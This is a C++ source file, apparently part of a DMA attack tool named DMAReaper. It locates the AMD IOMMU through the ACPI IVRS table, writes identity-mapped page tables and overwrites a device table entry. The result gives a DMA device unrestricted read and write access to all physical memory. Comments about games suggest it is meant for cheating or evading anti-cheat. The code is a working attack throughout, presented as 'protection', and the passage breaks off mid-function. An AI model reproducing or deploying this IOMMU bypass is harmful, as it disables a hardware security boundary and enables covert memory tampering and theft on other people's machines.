/**
 * @file DMAReaper.cpp
 * @brief DMAReaper Implementation - AMD IOMMU Bypass
 */

#include "DMAReaper.h"
#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <stdexcept>

//-----------------------------------------------------------------------------
// Constructor / Destructor
//-----------------------------------------------------------------------------

DMAReaper::DMAReaper() {
}

DMAReaper::~DMAReaper() {
    Close();
}

//-----------------------------------------------------------------------------
// Initialization
//-----------------------------------------------------------------------------

bool DMAReaper::Initialize(const char* device, const char* remote) {
    LC_CONFIG config = { 0 };
    config.dwVersion = LC_CONFIG_VERSION;
    config.dwPrintfVerbosity = m_config.verbose ? LC_CONFIG_PRINTF_V : 0;

    bool isRemoteDevice = (strncmp(device, "rpc://", 6) == 0) ||
                          (strncmp(device, "rawudp://", 9) == 0);

    if (remote && remote[0] != '\0') {
        strncpy_s(config.szRemote, remote, MAX_PATH - 1);
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to remote: %s (device: %s)\n", remote, device);
    } else if (isRemoteDevice) {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to: %s\n", device);
    } else {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Initializing local device: %s\n", device);
    }

    PLC_CONFIG_ERRORINFO pErrorInfo = nullptr;
    m_hLC = LcCreateEx(&config, &pErrorInfo);

    if (!m_hLC) {
        LogUI("[-] Unable to initialize DMA device\n");
        if (pErrorInfo) {
            if (pErrorInfo->cwszUserText > 0) {
                LogVerbose("[-] Error: %S\n", pErrorInfo->wszUserText);
            }
            LcMemFree(pErrorInfo);
        }
        return false;
    }

    if (pErrorInfo) {
        LcMemFree(pErrorInfo);
    }

    LogUI("[+] DMA device connected\n");
    LogVerbose("[+] LeechCore device initialized: %s\n", config.szDeviceName);
    return true;
}

void DMAReaper::Close() {
    if (m_hLC) {
        LcClose(m_hLC);
        m_hLC = nullptr;
    }
}

//-----------------------------------------------------------------------------
// Logging helpers
//-----------------------------------------------------------------------------

void DMAReaper::Log(LogLevel level, const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(level, buffer, m_logUserData);
    }
}

void DMAReaper::LogUI(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::UI, buffer, m_logUserData);
    }
}

void DMAReaper::LogVerbose(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::Verbose, buffer, m_logUserData);
    }
}

//-----------------------------------------------------------------------------
// Memory Access
//-----------------------------------------------------------------------------

bool DMAReaper::ReadBytes(uint64_t addr, size_t size, uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcRead(m_hLC, addr, (DWORD)size, buffer) != 0;
}

bool DMAReaper::WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcWrite(m_hLC, addr, (DWORD)size, (PBYTE)buffer) != 0;
}

uint64_t DMAReaper::ReadU64(uint64_t addr) {
    uint64_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U64");
    }
    return value;
}

uint32_t DMAReaper::ReadU32(uint64_t addr) {
    uint32_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U32");
    }
    return value;
}

bool DMAReaper::WriteU64(uint64_t addr, uint64_t value) {
    return WriteBytes(addr, sizeof(uint64_t), (const uint8_t*)&value);
}

bool DMAReaper::WriteU32(uint64_t addr, uint32_t value) {
    return WriteBytes(addr, sizeof(uint32_t), (const uint8_t*)&value);
}

//-----------------------------------------------------------------------------
// ACPI Table Search
//-----------------------------------------------------------------------------

bool DMAReaper::ExtractExitBootServices(const uint8_t* efiTableData, size_t size, uint64_t efiTableAddr) {
    if (size < 0x60) return false;
    uint32_t revision = *(uint32_t*)(efiTableData + 0x20);
    uint64_t bsPtr = *(uint64_t*)(efiTableData + 0x60);
    if (revision == 0 || bsPtr == 0 || bsPtr % 8 != 0) return false;
    return true;
}

uint64_t DMAReaper::FindAcpiVendorTable(uint64_t efiSystemTableAddr) {
    uint8_t efiData[0x80];
    if (!ReadBytes(efiSystemTableAddr, sizeof(efiData), efiData)) {
        return 0;
    }

    uint64_t numTableEntries = *(uint64_t*)(efiData + 0x68);
    uint64_t configTablePtr = *(uint64_t*)(efiData + 0x70);

    if (numTableEntries == 0 || numTableEntries > 100 || configTablePtr == 0) {
        return 0;
    }

    for (uint64_t i = 0; i < numTableEntries; i++) {
        EFI_CONFIGURATION_TABLE entry;
        if (!ReadBytes(configTablePtr + i * sizeof(entry), sizeof(entry), (uint8_t*)&entry)) {
            continue;
        }

        if (memcmp(entry.VendorGuid, ACPI20_GUID, sizeof(ACPI20_GUID)) == 0) {
            return entry.VendorTable;
        }
    }
    return 0;
}

uint64_t DMAReaper::FindDmarFromRsdp(uint64_t rsdpAddr) {
    ACPI_RSDP rsdp;
    if (!ReadBytes(rsdpAddr, sizeof(rsdp), (uint8_t*)&rsdp)) {
        return 0;
    }

    uint64_t xsdtAddr = (rsdp.Revision >= 2) ? rsdp.XsdtAddress : rsdp.RsdtAddress;
    if (xsdtAddr == 0) return 0;

    ACPI_TABLE_HEADER xsdtHeader;
    if (!ReadBytes(xsdtAddr, sizeof(xsdtHeader), (uint8_t*)&xsdtHeader)) {
        return 0;
    }

    size_t entrySize = (rsdp.Revision >= 2) ? 8 : 4;
    size_t numEntries = (xsdtHeader.Length - sizeof(ACPI_TABLE_HEADER)) / entrySize;

    for (size_t i = 0; i < numEntries; i++) {
        uint64_t tableAddr = 0;
        uint64_t entryAddr = xsdtAddr + sizeof(ACPI_TABLE_HEADER) + i * entrySize;

        if (entrySize == 8) {
            if (!ReadBytes(entryAddr, 8, (uint8_t*)&tableAddr)) continue;
        } else {
            uint32_t addr32 = 0;
            if (!ReadBytes(entryAddr, 4, (uint8_t*)&addr32)) continue;
            tableAddr = addr32;
        }

        if (tableAddr == 0) continue;

        char sig[5] = {0};
        if (!ReadBytes(tableAddr, 4, (uint8_t*)sig)) continue;

        if (memcmp(sig, "IVRS", 4) == 0) {
            return tableAddr;
        }
    }
    return 0;
}

uint64_t DMAReaper::SearchForAllTables(int maxAttempts) {
    LogVerbose("[*] Scanning for IVRS table...\n");
    m_seenCandidates.clear();

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }
        if (batchAddrs.empty()) break;

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) continue;

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < 8) continue;

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                for (DWORD offset = 0; offset + 8 <= dataLen; offset++) {
                    // Check for IVRS
                    if (offset + 4 <= dataLen && memcmp(data + offset, "IVRS", 4) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);
                            if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                                ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);
                                if (hdr->Length >= sizeof(ACPI_TABLE_HEADER) && hdr->Length < 0x10000) {
                                    LcMemFree(ppMEMs);
                                    return absAddr;
                                }
                            }
                        }
                    }
                }
            }
            LcMemFree(ppMEMs);
        }
    }
    return 0;
}

//-----------------------------------------------------------------------------
// IOMMU Functions
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindIommuMmioBase() {
    LogUI("[*] Scanning for IOMMU...\n");
    LogVerbose("[*] Searching for IVRS table to locate IOMMU MMIO base...\n");

    uint64_t ivrsAddr = SearchForAllTables(m_config.intensity);
    if (ivrsAddr == 0) {
        LogUI("[-] Failed to find IOMMU table\n");
        LogVerbose("[-] Failed to find IVRS table\n");
        return 0;
    }

    uint8_t sig[4];
    if (!ReadBytes(ivrsAddr, 4, sig) || memcmp(sig, "IVRS", 4) != 0) {
        LogVerbose("[-] Found table is not IVRS\n");
        return 0;
    }

    IVRS_HEADER ivrsHeader;
    if (!ReadBytes(ivrsAddr, sizeof(ivrsHeader), (uint8_t*)&ivrsHeader)) {
        LogVerbose("[-] Failed to read IVRS header\n");
        return 0;
    }

    LogVerbose("[+] IVRS table found at: 0x%016llX (Length: %u)\n", ivrsAddr, ivrsHeader.Header.Length);

    std::vector<uint8_t> tableData(ivrsHeader.Header.Length);
    if (!ReadBytes(ivrsAddr, ivrsHeader.Header.Length, tableData.data())) {
        LogVerbose("[-] Failed to read full IVRS table\n");
        return 0;
    }

    size_t offset = sizeof(IVRS_HEADER);
    while (offset < ivrsHeader.Header.Length) {
        uint8_t blockType = tableData[offset];
        uint16_t blockLength = *(uint16_t*)(tableData.data() + offset + 2);
        if (blockLength == 0) break;

        if (blockType == 0x10 || blockType == 0x11 || blockType == 0x40) {
            if (offset + 16 <= ivrsHeader.Header.Length) {
                uint64_t mmioBase = *(uint64_t*)(tableData.data() + offset + 8);
                LogUI("[+] IOMMU found\n");
                LogVerbose("[+] Found IOMMU MMIO Base: 0x%016llX\n", mmioBase);
                return mmioBase;
            }
        }
        offset += blockLength;
    }

    LogUI("[-] IOMMU not configured\n");
    LogVerbose("[-] No IVHD block found in IVRS table\n");
    return 0;
}

uint64_t DMAReaper::GetDeviceTableBase(uint64_t mmioBase) {
    uint32_t devTableBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t devTableBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
    uint64_t devTableBase = ((uint64_t)devTableBaseHigh << 32) | devTableBaseLow;
    return devTableBase & 0xFFFFFFFFFFFFF000ULL;
}

bool DMAReaper::ReadDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, AMD_DEVICE_TABLE_ENTRY& dte) {
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));
    return ReadBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (uint8_t*)&dte);
}

bool DMAReaper::WriteDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, const AMD_DEVICE_TABLE_ENTRY& dte) {
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));
    return WriteBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (const uint8_t*)&dte);
}

//-----------------------------------------------------------------------------
// Page Table Construction
//-----------------------------------------------------------------------------

uint64_t DMAReaper::FindUnusedPhysicalMemory() {
    // Find a region of physical memory that appears unused
    // We need ~2MB for our page tables
    //
    // IMPORTANT: The 1GB-2GB range (0x40000000-0x80000000) gets corrupted after
    // certain games run. We search in higher memory (above 4GB) where there's
    // typically more free space and less chance of interference.
    //
    // Search strategy:
    //   1. First try high memory (above 4GB) - safest
    //   2. Then try RAM_SIZE - 512MB region (near top of RAM)
    //   3. Fallback to a proportional address based on RAM size

    LogVerbose("[*] Searching for unused physical memory region...\n");

    const uint64_t REGION_SIZE = 0x200000;   // 2MB needed

    // Calculate RAM size in bytes (use config or default to 16GB)
    uint64_t ramSizeBytes = m_config.ramSizeGB * (1ULL << 30);
    if (ramSizeBytes < (4ULL << 30)) {
        ramSizeBytes = 16ULL << 30;  // Default to 16GB if not set
    }

    // Strategy 1: Search high memory (4GB to RAM_SIZE - 1GB)
    // This region is typically less used by the OS kernel and games
    uint64_t highStart = 4ULL << 30;  // 4GB
    uint64_t highEnd = ramSizeBytes - (1ULL << 30);  // RAM_SIZE - 1GB

    LogVerbose("[*] Searching high memory (0x%llX - 0x%llX)...\n", highStart, highEnd);

    for (uint64_t addr = highStart; addr < highEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        // Sample a few pages in this region
        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            // Check if page is all zeros or all 0xFF (likely unused)
            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Strategy 2: Try near top of RAM (RAM_SIZE - 512MB to RAM_SIZE - 256MB)
    // This region is often unused physical memory holes
    uint64_t topStart = ramSizeBytes - (512ULL << 20);  // RAM_SIZE - 512MB
    uint64_t topEnd = ramSizeBytes - (256ULL << 20);    // RAM_SIZE - 256MB

    LogVerbose("[*] Searching near top of RAM (0x%llX - 0x%llX)...\n", topStart, topEnd);

    for (uint64_t addr = topStart; addr < topEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Fallback: Use 75% of RAM as base address
    // This is typically safe as it's above where most kernel data resides
    uint64_t fallbackAddr = (ramSizeBytes * 3) / 4;  // 75% of RAM
    fallbackAddr &= ~(REGION_SIZE - 1);              // Align to 2MB

    LogVerbose("[!] No clearly unused region found, using fallback: 0x%016llX\n", fallbackAddr);
    return fallbackAddr;
}

uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    // Use RAM size from config (default 64GB if not specified)
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;  // Max 512GB (PDPT limit)

    LogVerbose("[*] Building identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB

    const uint64_t PERM_BITS = (1ULL << 0) | (1ULL << 61) | (1ULL << 62);
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    LogVerbose("    PML4 address:  0x%016llX\n", pml4Addr);
    LogVerbose("    PDPT address:  0x%016llX\n", pdptAddr);
    LogVerbose("    PD base addr:  0x%016llX\n", pdBaseAddr);

    // Build PML4
    LogVerbose("[*] Writing PML4 table...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    LogVerbose("    PML4[0] = 0x%016llX\n", pml4Entries[0]);
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    // Build PDPT
    LogVerbose("[*] Writing PDPT table (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < numGbToMap; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }
    LogVerbose("    PDPT entries written: %d\n", numGbToMap);

    // Build PD tables
    LogVerbose("[*] Writing %d PD tables (each covers 1GB)...\n", numGbToMap);
    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }

        // Log progress every 8GB
        if ((pdIndex + 1) % 8 == 0) {
            LogVerbose("    PD tables written: %d/%d (%d GB mapped)\n",
                      pdIndex + 1, numGbToMap, pdIndex + 1);
        }
    }

    // Calculate total page table size
    int totalPages = 2 + numGbToMap;  // PML4 + PDPT + PD tables
    LogVerbose("[+] Page tables built successfully!\n");
    LogVerbose("    Total pages used: %d (0x%X bytes)\n", totalPages, totalPages * 0x1000);
    LogVerbose("    Memory mapped: %d GB (0x%llX - 0x%llX)\n",
              numGbToMap, 0ULL, (uint64_t)numGbToMap * 0x40000000ULL - 1);

    return pml4Addr;
}

//-----------------------------------------------------------------------------
// Preemptive Protection
//-----------------------------------------------------------------------------

bool DMAReaper::PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    LogUI("[*] Applying protection...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  Preemptive Protection\n");
    LogVerbose("============================================================\n");
    LogVerbose("  MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    // Step 1: Get Device Table Base
    LogVerbose("[*] Step 1: Locating Device Table Base...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        LogUI("[-] Failed to locate device table\n");
        LogVerbose("[-] Failed to get Device Table Base\n");
        return false;
    }
    LogVerbose("[+] Device Table Base: 0x%016llX\n\n", deviceTableBase);

    // Step 2: Read current DTE
    LogVerbose("[*] Step 2: Reading current DTE...\n");
    AMD_DEVICE_TABLE_ENTRY currentDte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, currentDte)) {
        LogVerbose("[-] Failed to read current DTE\n");
        return false;
    }

    bool currentValid = (currentDte.qword0 & 0x1) != 0;
    int currentMode = (currentDte.qword0 >> 9) & 0x7;
    uint64_t currentRoot = currentDte.qword0 & 0x000FFFFFFFFFF000ULL;

    LogVerbose("[+] Current DTE: Valid=%s, Mode=%d, Root=0x%016llX\n\n",
          currentValid ? "YES" : "NO", currentMode, currentRoot);

    // Step 3: Find memory for page tables
    LogVerbose("[*] Step 3: Finding memory for page tables...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find unused memory\n");
        return false;
    }

    // Step 4: Build identity-mapped page tables
    LogUI("[*] Building page tables...\n");
    LogVerbose("[*] Step 4: Building page tables...\n");
    uint64_t pageTableRoot = BuildIdentityPageTables(tableMemory);
    if (pageTableRoot == 0) {
        LogUI("[-] Failed to build page tables\n");
        LogVerbose("[-] Failed to build page tables\n");
        return false;
    }
    LogVerbose("[+] Page tables at: 0x%016llX\n\n", pageTableRoot);

    // Step 5: Create new DTE
    LogVerbose("[*] Step 5: Creating new DTE...\n");
    AMD_DEVICE_TABLE_ENTRY newDte;
    newDte.qword0 = 0x6000000000000000ULL |
                    (pageTableRoot & 0x000FFFFFFFFFF000ULL) |
                    (4ULL << 9) |  // Mode = 4 (4-level paging)
                    0x3;           // Valid=1, TV=1
    newDte.qword1 = currentDte.qword1 != 0 ? currentDte.qword1 : 0x0000010000000001ULL;
    newDte.qword2 = currentDte.qword2;
    newDte.qword3 = 0;

    // Step 6: Write new DTE
    LogUI("[*] Configuring device...\n");
    LogVerbose("[*] Step 6: Writing new DTE...\n");
    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        LogUI("[-] Failed to configure device\n");
        LogVerbose("[-] Failed to write DTE\n");
        return false;
    }

    // Reinforce DTE write
    for (int i = 0; i < 10; i++) {
        WriteDeviceTableEntry(deviceTableBase, deviceId, newDte);
        Sleep(5);
    }
    LogVerbose("[+] DTE written successfully\n\n");

    // Step 7: Verify DTE
    LogVerbose("[*] Step 7: Verifying DTE...\n");
    AMD_DEVICE_TABLE_ENTRY verifyDte;
    bool verified = false;
    if (ReadDeviceTableEntry(deviceTableBase, deviceId, verifyDte)) {
        uint64_t verifyRoot = verifyDte.qword0 & 0x000FFFFFFFFFF000ULL;
        int verifyMode = (verifyDte.qword0 >> 9) & 0x7;
        bool verifyValid = (verifyDte.qword0 & 0x1) != 0;
        bool verifyTV = (verifyDte.qword0 & 0x2) != 0;

        LogVerbose("    Read back DTE:\n");
        LogVerbose("      qword0: 0x%016llX\n", verifyDte.qword0);
        LogVerbose("      qword1: 0x%016llX\n", verifyDte.qword1);
        LogVerbose("      Valid: %s, TV: %s, Mode: %d\n",
                  verifyValid ? "YES" : "NO",
                  verifyTV ? "YES" : "NO",
                  verifyMode);
        LogVerbose("      Page Table Root: 0x%016llX\n", verifyRoot);

        if (verifyRoot == pageTableRoot && verifyMode == 4 && verifyValid && verifyTV) {
            LogVerbose("[+] DTE verification PASSED!\n\n");
            verified = true;
        } else {
            LogVerbose("[!] WARNING: DTE values unexpected!\n");
            LogVerbose("    Expected Root: 0x%016llX, Got: 0x%016llX\n", pageTableRoot, verifyRoot);
            LogVerbose("    Expected Mode: 4, Got: %d\n", verifyMode);
        }
    } else {
        LogVerbose("[-] Failed to read back DTE for verification!\n");
    }

    // Step 8: Verify page tables
    LogVerbose("[*] Step 8: Verifying page tables...\n");
    bool pageTableVerified = false;

    // Read back and verify PML4
    uint8_t pml4Verify[0x1000] = {0};
    if (ReadBytes(pageTableRoot, 0x1000, pml4Verify)) {
        uint64_t* pml4Entries = (uint64_t*)pml4Verify;
        uint64_t expectedPdpt = (pageTableRoot + 0x1000) | ((1ULL << 0) | (1ULL << 61) | (1ULL << 62));

        if (pml4Entries[0] == expectedPdpt) {
            LogVerbose("    PML4[0] verification PASSED (0x%016llX)\n", pml4Entries[0]);

            // Verify PDPT
            uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
            uint8_t pdptVerify[0x1000] = {0};
            if (ReadBytes(pdptAddr, 0x1000, pdptVerify)) {
                uint64_t* pdptEntries = (uint64_t*)pdptVerify;
                int validEntries = 0;
                for (int i = 0; i < 512 && pdptEntries[i] != 0; i++) {
                    if (pdptEntries[i] & 0x1) validEntries++;
                }
                LogVerbose("    PDPT verification: %d valid entries found\n", validEntries);

                // Verify first PD entry
                if (validEntries > 0) {
                    uint64_t pd0Addr = pdptEntries[0] & 0x000FFFFFFFFFF000ULL;
                    uint8_t pd0Verify[0x1000] = {0};
                    if (ReadBytes(pd0Addr, 0x1000, pd0Verify)) {
                        uint64_t* pd0Entries = (uint64_t*)pd0Verify;
                        // First PD entry should map physical address 0
                        uint64_t expectedPd0 = 0x0 | (1ULL << 0) | (1ULL << 61) | (1ULL << 62) | (1ULL << 7);
                        if (pd0Entries[0] == expectedPd0) {
                            LogVerbose("    PD[0][0] verification PASSED (maps 0x0)\n");
                            pageTableVerified = true;
                        } else {
                            LogVerbose("    PD[0][0] unexpected: 0x%016llX (expected 0x%016llX)\n",
                                      pd0Entries[0], expectedPd0);
                        }
                    }
                }
            }
        } else {
            LogVerbose("    PML4[0] mismatch: got 0x%016llX, expected 0x%016llX\n",
                      pml4Entries[0], expectedPdpt);
        }
    } else {
        LogVerbose("[-] Failed to read back PML4 for verification!\n");
    }

    if (pageTableVerified) {
        LogVerbose("[+] Page table verification PASSED!\n\n");
    } else {
        LogVerbose("[!] Page table verification FAILED or incomplete\n\n");
    }

    LogVerbose("\n============================================================\n");
    LogVerbose("  Preemptive Protection Complete\n");
    LogVerbose("============================================================\n");
    LogVerbose("  DTE Verified: %s\n", verified ? "YES" : "NO");
    LogVerbose("  Page Tables Verified: %s\n", pageTableVerified ? "YES" : "NO");
    LogVerbose("  Page Table Root: 0x%016llX\n", pageTableRoot);
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    return verified && pageTableVerified;
}

//-----------------------------------------------------------------------------
// Device Table Scanning
//-----------------------------------------------------------------------------

bool DMAReaper::AnalyzePageTableRanges(uint64_t pageTableRoot, int pagingMode) {
    if (pagingMode == 0 || pageTableRoot == 0) {
        LogVerbose("  Passthrough mode - all memory accessible\n");
        return true;
    }

    // Use RAM size from device.info (already passed via config)
    uint64_t ramGigabytes = m_config.ramSizeGB;
    if (ramGigabytes == 0) {
        ramGigabytes = 64;  // Default fallback
    }

    // Cap at 512GB (one PML4 entry covers 512GB)
    if (ramGigabytes > 512) ramGigabytes = 512;

    LogVerbose("  Using RAM size from device.info: %llu GB\n", ramGigabytes);

    // Read PML4
    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        LogVerbose("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;

    if (!(pml4Entries[0] & 0x1)) {
        LogVerbose("  BLOCKED: All memory (PML4[0] not present)\n");
        LogVerbose("\n  Allowed RAM Regions: NONE\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        LogVerbose("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t* pdptEntries = (uint64_t*)pdptData;

    // Collect allowed and blocked ranges
    struct MemRange {
        uint64_t start;
        uint64_t end;
        bool allowed;
        bool ir;  // IO Read
        bool iw;  // IO Write
    };
    std::vector<MemRange> ranges;

    uint64_t totalAllowedGB = 0;
    uint64_t totalBlockedGB = 0;

    // Scan PDPT entries (each covers 1GB)
    for (uint64_t gb = 0; gb < ramGigabytes && gb < 512; gb++) {
        uint64_t entry = pdptEntries[gb];
        bool present = (entry & 0x1) != 0;
        bool ir = (entry & (1ULL << 61)) != 0;
        bool iw = (entry & (1ULL << 62)) != 0;

        uint64_t startAddr = gb * 0x40000000ULL;  // 1GB per entry
        uint64_t endAddr = startAddr + 0x40000000ULL - 1;

        if (present) {
            totalAllowedGB++;
            // Merge with previous range if same type
            if (!ranges.empty() && ranges.back().allowed &&
                ranges.back().ir == ir && ranges.back().iw == iw &&
                ranges.back().end + 1 == startAddr) {
                ranges.back().end = endAddr;
            } else {
                ranges.push_back({startAddr, endAddr, true, ir, iw});
            }
        } else {
            totalBlockedGB++;
            // Merge with previous blocked range
            if (!ranges.empty() && !ranges.back().allowed &&
                ranges.back().end + 1 == startAddr) {
                ranges.back().end = endAddr;
            } else {
                ranges.push_back({startAddr, endAddr, false, false, false});
            }
        }
    }

    // Print summary
    LogVerbose("\n  Summary: ALLOWED %llu GB, BLOCKED %llu GB\n", totalAllowedGB, totalBlockedGB);

    // Print detailed allowed regions
    LogVerbose("\n  ============================================================\n");
    LogVerbose("  ALLOWED RAM Regions (device can access):\n");
    LogVerbose("  ============================================================\n");

    bool hasAllowed = false;
    for (const auto& r : ranges) {
        if (r.allowed) {
            hasAllowed = true;
            uint64_t sizeBytes = r.end - r.start + 1;
            uint64_t sizeMB = sizeBytes / (1024 * 1024);
            uint64_t sizeGB = sizeBytes / (1024 * 1024 * 1024);

            if (sizeGB > 0) {
                LogVerbose("    0x%012llX - 0x%012llX  (%llu GB)  [R:%s W:%s]\n",
                    r.start, r.end, sizeGB,
                    r.ir ? "YES" : "NO", r.iw ? "YES" : "NO");
            } else {
                LogVerbose("    0x%012llX - 0x%012llX  (%llu MB)  [R:%s W:%s]\n",
                    r.start, r.end, sizeMB,
                    r.ir ? "YES" : "NO", r.iw ? "YES" : "NO");
            }
        }
    }

    if (!hasAllowed) {
        LogVerbose("    NONE - All memory blocked!\n");
    }

    // Print detailed blocked regions
    LogVerbose("\n  ============================================================\n");
    LogVerbose("  BLOCKED RAM Regions (device cannot access):\n");
    LogVerbose("  ============================================================\n");

    bool hasBlocked = false;
    for (const auto& r : ranges) {
        if (!r.allowed) {
            hasBlocked = true;
            uint64_t sizeBytes = r.end - r.start + 1;
            uint64_t sizeMB = sizeBytes / (1024 * 1024);
            uint64_t sizeGB = sizeBytes / (1024 * 1024 * 1024);

            if (sizeGB > 0) {
                LogVerbose("    0x%012llX - 0x%012llX  (%llu GB)\n",
